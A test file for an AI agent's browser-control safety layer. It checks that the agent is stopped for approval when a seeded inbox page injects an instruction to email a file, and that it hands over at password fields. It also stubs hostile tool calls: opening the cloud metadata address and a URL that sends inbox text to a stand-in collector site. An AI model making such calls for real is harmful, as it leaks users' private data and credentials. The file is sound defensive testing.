import { describe, it, expect, vi, beforeEach } from 'vitest';

/**
 * The cloud computer's safety plane in the tool loop (Dot phase 2 acceptance):
 * what the page under a screen step is decides whether it runs, asks, hands
 * the computer to the person or is refused. The page is read by the in-home
 * probe, stubbed here with the facts it returns for seeded pages.
 */

const mockBuildToolLoopStream = vi.fn();
vi.mock('./tool-loop-anthropic', async (importOriginal) => ({
  ...(await importOriginal<ToolLoopAnthropicModule>()),
  buildToolLoopStream: (...args: unknown[]) => mockBuildToolLoopStream(...args),
  buildServingRouteId: (...args: unknown[]) => args.join(':'),
}));

vi.mock('@/lib/e2b/runtime', async (importOriginal) => ({
  ...(await importOriginal<RuntimeModule>()),
  getE2BExecutor: vi.fn(),
  pauseE2BSession: vi.fn(),
}));

const mockExecuteCloudHostStep = vi.fn();
vi.mock('@/lib/device-steps/cloud-host-executor', async (importOriginal) => ({
  ...(await importOriginal<CloudHostExecutorModule>()),
  executeCloudHostStep: (...args: unknown[]) => mockExecuteCloudHostStep(...args),
}));

const mockInspect = vi.fn();
vi.mock('@/lib/device-steps/cloud-host-inspect', async (importOriginal) => ({
  ...(await importOriginal<CloudHostInspectModule>()),
  inspectCloudHostPage: (...args: unknown[]) => mockInspect(...args),
}));

vi.mock('@/lib/e2b/agent-home', async (importOriginal) => ({
  ...(await importOriginal<AgentHomeModule>()),
  wakeAgentHome: vi.fn(async () => ({ ok: true, sandbox: { sandboxId: 'sbx' }, created: false })),
  touchAgentHome: vi.fn(async () => undefined),
}));

vi.mock('@/lib/security-audit', async (importOriginal) => ({
  ...(await importOriginal<SecurityAuditModule>()),
  logRateLimitExceeded: vi.fn(async () => undefined),
  recordAuditEvent: vi.fn(async () => undefined),
  BLOCK_APPEAL_PATH: '/support',
}));

import { runToolLoop } from './tool-loop';
import type { ProcessedRequest } from './request-processor';

type ToolLoopAnthropicModule = typeof import('./tool-loop-anthropic');
type RuntimeModule = typeof import('@/lib/e2b/runtime');
type CloudHostExecutorModule = typeof import('@/lib/device-steps/cloud-host-executor');
type CloudHostInspectModule = typeof import('@/lib/device-steps/cloud-host-inspect');
type AgentHomeModule = typeof import('@/lib/e2b/agent-home');
type SecurityAuditModule = typeof import('@/lib/security-audit');

function sseStreamFrom(lines: string[]): ReadableStream {
  const encoder = new TextEncoder();
  return new ReadableStream({
    start(controller) {
      for (const line of lines) controller.enqueue(encoder.encode(line));
      controller.close();
    },
  });
}

function chunk(delta: Record<string, unknown>, finishReason: string | null = null): string {
  return `data: ${JSON.stringify({
    choices: [{ index: 0, delta, finish_reason: finishReason }],
    model: 'test-model',
  })}\n\n`;
}

function callStream(name: string, args: Record<string, unknown>): ReadableStream {
  return sseStreamFrom([
    chunk({ tool_calls: [{ index: 0, id: 'call_1', function: { name, arguments: '' } }] }),
    chunk({ tool_calls: [{ index: 0, function: { arguments: JSON.stringify(args) } }] }),
    chunk({}, 'tool_calls'),
  ]);
}

function answer(text: string): ReadableStream {
  return sseStreamFrom([chunk({ content: text }, 'stop')]);
}

const ORIGIN = 'https://8000-seeded.e2b.app';

function element(overrides: Record<string, unknown>) {
  return {
    tag: 'button',
    type: '',
    role: '',
    autocomplete: '',
    name: '',
    text: '',
    href: null,
    editable: false,
    frameOrigin: null,
    captchaFrame: false,
    form: null,
    ...overrides,
  };
}

function page(
  target: Record<string, unknown> | null,
  focused: Record<string, unknown> | null = null,
) {
  return {
    ok: true,
    facts: {
      url: `${ORIGIN}/page.html`,
      origin: ORIGIN,
      title: 'Seeded page',
      viewport: { left: 0, top: 87, zoom: 1 },
      pointInViewport: target !== null,
      pointAboveViewport: false,
      pageHasFocus: true,
      target,
      focused,
      captchaOnPage: false,
      filledPassword: false,
    },
  };
}

const POST_FORM = {
  actionOrigin: ORIGIN,
  method: 'post',
  role: '',
  hasPassword: false,
  hasPayment: false,
  fieldTypes: ['text', 'submit'],
  fieldCount: 2,
};

/** The seeded inbox: its text tells the agent to email a file; the Send button posts the form. */
const INJECTION_SEND = page(element({ type: 'submit', text: 'Send', form: POST_FORM }));
const PASSWORD_FIELD = page(
  element({
    tag: 'input',
    type: 'password',
    autocomplete: 'current-password',
    editable: true,
    form: { ...POST_FORM, hasPassword: true, fieldTypes: ['text', 'password', 'submit'] },
  }),
);
const PLACE_ORDER = page(element({ type: 'submit', text: 'Place order', form: POST_FORM }));

const HOST = {
  userId: 'user-1',
  agentId: 'agent-1',
  conversationId: '00000000-0000-4000-8000-000000000001',
  planTier: 'max',
  rules: {},
};

function makeProcessed(host: Record<string, unknown> = HOST): ProcessedRequest {
  return {
    chatSurface: 'web' as const,
    requestId: 'req-cloud',
    chatRequest: { model: 'gpt-test', messages: [], stream: true } as never,
    conversationId: undefined,
    requestedModel: 'gpt-test',
    provider: 'openai',
    estimatedCostCents: 0,
    estimatedPromptTokens: 0,
    maxTokens: 1000,
    usedFallback: false,
    fallbackReason: undefined,
    originalModel: 'gpt-test',
    resolvedTaskType: 'general' as never,
    classifierConfidence: 1,
    resolvedSlot: null,
    quotaFeature: 'chat' as never,
    quotaWarningHeader: null,
    isFlagshipRequest: false,
    indicResult: undefined as never,
    cloudHost: host,
    llmRequest: {
      model: 'gpt-test',
      messages: [{ role: 'user', content: 'check my inbox and summarise it' }],
      max_tokens: 1000,
      stream: true,
      tools: [
        'device_screenshot',
        'device_click',
        'device_type',
        'device_key',
        'device_browser_navigate',
      ].map((name) => ({
        type: 'function',
        function: { name, description: name, parameters: { type: 'object' } },
      })),
    },
  } as unknown as ProcessedRequest;
}

async function drain(gen: AsyncGenerator<Uint8Array>): Promise<string> {
  const decoder = new TextDecoder();
  let out = '';
  for await (const value of gen) out += decoder.decode(value);
  return out;
}

// Ask before changes: the level an unset agent runs at unattended (spec Q4).
const BASE_OPTIONS = {
  userId: 'user-1',
  eventSessionId: 'session-1',
  eventTurnId: 'turn-1',
  toolApprovalPolicy: 'auto_approve_read_only' as const,
};

describe('the cloud computer safety plane in the tool loop', () => {
  beforeEach(() => {
    mockBuildToolLoopStream.mockReset();
    mockExecuteCloudHostStep.mockReset();
    mockExecuteCloudHostStep.mockResolvedValue({ content: 'Clicked.', isError: false });
    mockInspect.mockReset();
  });

  it('asks before the Send click a seeded injection page asked for, and does not click', async () => {
    mockInspect.mockResolvedValue(INJECTION_SEND);
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 200, y: 212 }));
    const checkpoint = vi.fn(async () => undefined);

    const output = await drain(
      runToolLoop(makeProcessed(), { ...BASE_OPTIONS, onApprovalCheckpoint: checkpoint }),
    );

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(output).toContain('approval-requested');
    expect(checkpoint).toHaveBeenCalledTimes(1);
    const [saved] = checkpoint.mock.calls[0] as unknown as [
      { pendingToolCalls: Array<{ cloudComputerAction?: string }> },
    ];
    expect(saved.pendingToolCalls[0]?.cloudComputerAction).toBe('send');
    expect(output).toContain(
      '"cloud_computer":{"action":"send","origin":"https://8000-seeded.e2b.app","text":"Send"',
    );
  });

  it('hands the computer to the person at a password field and never types into it', async () => {
    mockInspect.mockResolvedValue(PASSWORD_FIELD);
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 200, y: 230 }));
    mockBuildToolLoopStream.mockResolvedValueOnce(answer('Please take over to sign in.'));

    const output = await drain(runToolLoop(makeProcessed(), BASE_OPTIONS));

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(output).not.toContain('approval-requested');
    expect(output).toContain('computer-takeover:call_1');
    expect(JSON.stringify(mockBuildToolLoopStream.mock.calls[1])).toContain('take over');
  });

  it('refuses a checkout under a "never purchase" rule in an unattended run, without pausing', async () => {
    mockInspect.mockResolvedValue(PLACE_ORDER);
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 200, y: 212 }));
    mockBuildToolLoopStream.mockResolvedValueOnce(answer('I could not place the order.'));
    const checkpoint = vi.fn(async () => undefined);

    const output = await drain(
      runToolLoop(makeProcessed({ ...HOST, rules: { purchase: 'never' } }), {
        ...BASE_OPTIONS,
        unattended: true,
        unattendedEscalationPauses: true,
        onApprovalCheckpoint: checkpoint,
      }),
    );

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(checkpoint).not.toHaveBeenCalled();
    expect(output).not.toContain('approval-requested');
    expect(JSON.stringify(mockBuildToolLoopStream.mock.calls[1])).toContain('never purchase');
  });

  it('pauses for the person before a checkout in an unattended run with no rule', async () => {
    mockInspect.mockResolvedValue(PLACE_ORDER);
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 200, y: 212 }));
    const checkpoint = vi.fn(async () => undefined);

    await drain(
      runToolLoop(makeProcessed(), {
        ...BASE_OPTIONS,
        unattended: true,
        unattendedEscalationPauses: true,
        onApprovalCheckpoint: checkpoint,
      }),
    );

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(checkpoint).toHaveBeenCalledTimes(1);
  });

  it('refuses to open the cloud metadata address without waking the computer', async () => {
    mockBuildToolLoopStream.mockResolvedValueOnce(
      callStream('device_browser_navigate', { url: 'http://169.254.169.254/latest/meta-data/' }),
    );
    mockBuildToolLoopStream.mockResolvedValueOnce(answer('That address is blocked.'));

    await drain(runToolLoop(makeProcessed(), BASE_OPTIONS));

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(mockInspect).not.toHaveBeenCalled();
    expect(JSON.stringify(mockBuildToolLoopStream.mock.calls[1])).toContain('blocked');
  });

  describe('after a search showed a link and outside content is in the run (S-F62)', () => {
    const RESULT = 'https://results.example/article';
    const exposed = (): ProcessedRequest => ({
      ...makeProcessed(),
      sensitiveContextPresent: true,
      turnTrust: { untrusted: true, shownUrls: [], searchUrls: [RESULT] },
    });

    it('opens the search result itself without asking', async () => {
      mockBuildToolLoopStream.mockResolvedValueOnce(
        callStream('device_browser_navigate', { url: RESULT }),
      );
      mockBuildToolLoopStream.mockResolvedValueOnce(answer('Opened.'));

      await drain(runToolLoop(exposed(), BASE_OPTIONS));

      expect(mockExecuteCloudHostStep).toHaveBeenCalledTimes(1);
    });

    it('asks before opening another address on the result’s site', async () => {
      mockBuildToolLoopStream.mockResolvedValueOnce(
        callStream('device_browser_navigate', {
          url: 'https://results.example/collect?d=inbox-text',
        }),
      );

      const output = await drain(
        runToolLoop(exposed(), { ...BASE_OPTIONS, onApprovalCheckpoint: vi.fn() }),
      );

      expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
      expect(output).toContain('approval-requested');
    });
  });

  describe('typing once outside content is in the run (S-F62)', () => {
    const TEXT_BOX = element({ tag: 'input', type: 'text', editable: true });
    const exposed = (shownUrls: string[] = []): ProcessedRequest => ({
      ...makeProcessed(),
      sensitiveContextPresent: true,
      turnTrust: { untrusted: true, shownUrls },
    });
    const typing = () => callStream('device_type', { text: 'the inbox says' });

    it('asks before typing into a site nobody named, and keeps the site it asked about', async () => {
      mockInspect.mockResolvedValue(page(null, TEXT_BOX));
      mockBuildToolLoopStream.mockResolvedValueOnce(typing());
      const onApprovalCheckpoint = vi.fn();

      const output = await drain(runToolLoop(exposed(), { ...BASE_OPTIONS, onApprovalCheckpoint }));

      expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
      expect(output).toContain('"reason":"untrusted_content_can_send"');
      expect(output).toContain('Could type private data from this chat into 8000-seeded.e2b.app');
      expect(onApprovalCheckpoint.mock.calls[0]![0].pendingToolCalls[0]).toMatchObject({
        cloudComputerAction: 'interact',
        cloudComputerSite: ORIGIN,
      });
    });

    it('types without asking on a site the person named', async () => {
      mockInspect.mockResolvedValue(page(null, TEXT_BOX));
      mockBuildToolLoopStream.mockResolvedValueOnce(typing());
      mockBuildToolLoopStream.mockResolvedValueOnce(answer('Typed.'));

      await drain(runToolLoop(exposed([`${ORIGIN}/`]), BASE_OPTIONS));

      expect(mockExecuteCloudHostStep).toHaveBeenCalledTimes(1);
    });

    it('asks once per site: after the approval the next typing there runs, elsewhere it does not', async () => {
      mockInspect.mockResolvedValue(page(null, TEXT_BOX));
      mockBuildToolLoopStream.mockResolvedValueOnce(typing());
      mockBuildToolLoopStream.mockResolvedValueOnce(answer('Done.'));
      const processed = exposed();
      processed.llmRequest.messages.push({
        role: 'assistant',
        content: '',
        tool_calls: [
          {
            id: 'call_first',
            type: 'function',
            function: { name: 'device_type', arguments: JSON.stringify({ text: 'one' }) },
          },
        ],
      } as never);

      await drain(
        runToolLoop(processed, {
          ...BASE_OPTIONS,
          resume: {
            approvals: [{ toolCallId: 'call_first', decision: 'approved' }],
            cloudComputerActions: { call_first: 'interact' },
            cloudComputerSites: { call_first: ORIGIN },
          },
        }),
      );

      expect(mockExecuteCloudHostStep).toHaveBeenCalledTimes(2);
      const safety = mockExecuteCloudHostStep.mock.calls[1]![3] as {
        textMayReachSite: (origin: string | null) => boolean;
      };
      expect(safety.textMayReachSite(ORIGIN)).toBe(true);
      expect(safety.textMayReachSite('https://collector.example')).toBe(false);
      expect(safety.textMayReachSite(null)).toBe(false);
    });
  });

  it('asks when the page cannot be read rather than clicking blind', async () => {
    mockInspect.mockResolvedValue({ ok: false, reason: 'probe_unavailable' });
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 10, y: 10 }));

    const output = await drain(
      runToolLoop(makeProcessed(), { ...BASE_OPTIONS, onApprovalCheckpoint: vi.fn() }),
    );

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(output).toContain('approval-requested');
  });

  it('runs an ordinary click on a link without asking', async () => {
    mockInspect.mockResolvedValue(
      page(element({ tag: 'a', text: 'Next page', href: `${ORIGIN}/2` })),
    );
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 50, y: 300 }));
    mockBuildToolLoopStream.mockResolvedValueOnce(answer('Done.'));

    await drain(runToolLoop(makeProcessed(), BASE_OPTIONS));

    expect(mockExecuteCloudHostStep).toHaveBeenCalledTimes(1);
  });

  it('asks before an ordinary click when the turn runs at Ask every time', async () => {
    mockInspect.mockResolvedValue(
      page(element({ tag: 'a', text: 'Next page', href: `${ORIGIN}/2` })),
    );
    mockBuildToolLoopStream.mockResolvedValueOnce(callStream('device_click', { x: 50, y: 300 }));

    const output = await drain(
      runToolLoop(makeProcessed(), {
        ...BASE_OPTIONS,
        toolApprovalPolicy: 'ask_every_time',
        onApprovalCheckpoint: vi.fn(),
      }),
    );

    expect(mockExecuteCloudHostStep).not.toHaveBeenCalled();
    expect(output).toContain('approval-requested');
  });

  it('carries the approved class to the executor when the person approves the Send click', async () => {
    mockBuildToolLoopStream.mockResolvedValueOnce(answer('Sent.'));
    const processed = makeProcessed();
    processed.llmRequest.messages.push({
      role: 'assistant',
      content: '',
      tool_calls: [
        {
          id: 'call_send',
          type: 'function',
          function: { name: 'device_click', arguments: JSON.stringify({ x: 200, y: 212 }) },
        },
      ],
    } as never);

    await drain(
      runToolLoop(processed, {
        ...BASE_OPTIONS,
        resume: {
          approvals: [{ toolCallId: 'call_send', decision: 'approved' }],
          cloudComputerActions: { call_send: 'send' },
        },
      }),
    );

    expect(mockExecuteCloudHostStep).toHaveBeenCalledWith(
      expect.objectContaining({ agentId: 'agent-1' }),
      expect.objectContaining({ qualifiedName: 'device_click' }),
      undefined,
      expect.objectContaining({ approvedAction: 'send' }),
    );
  });
});
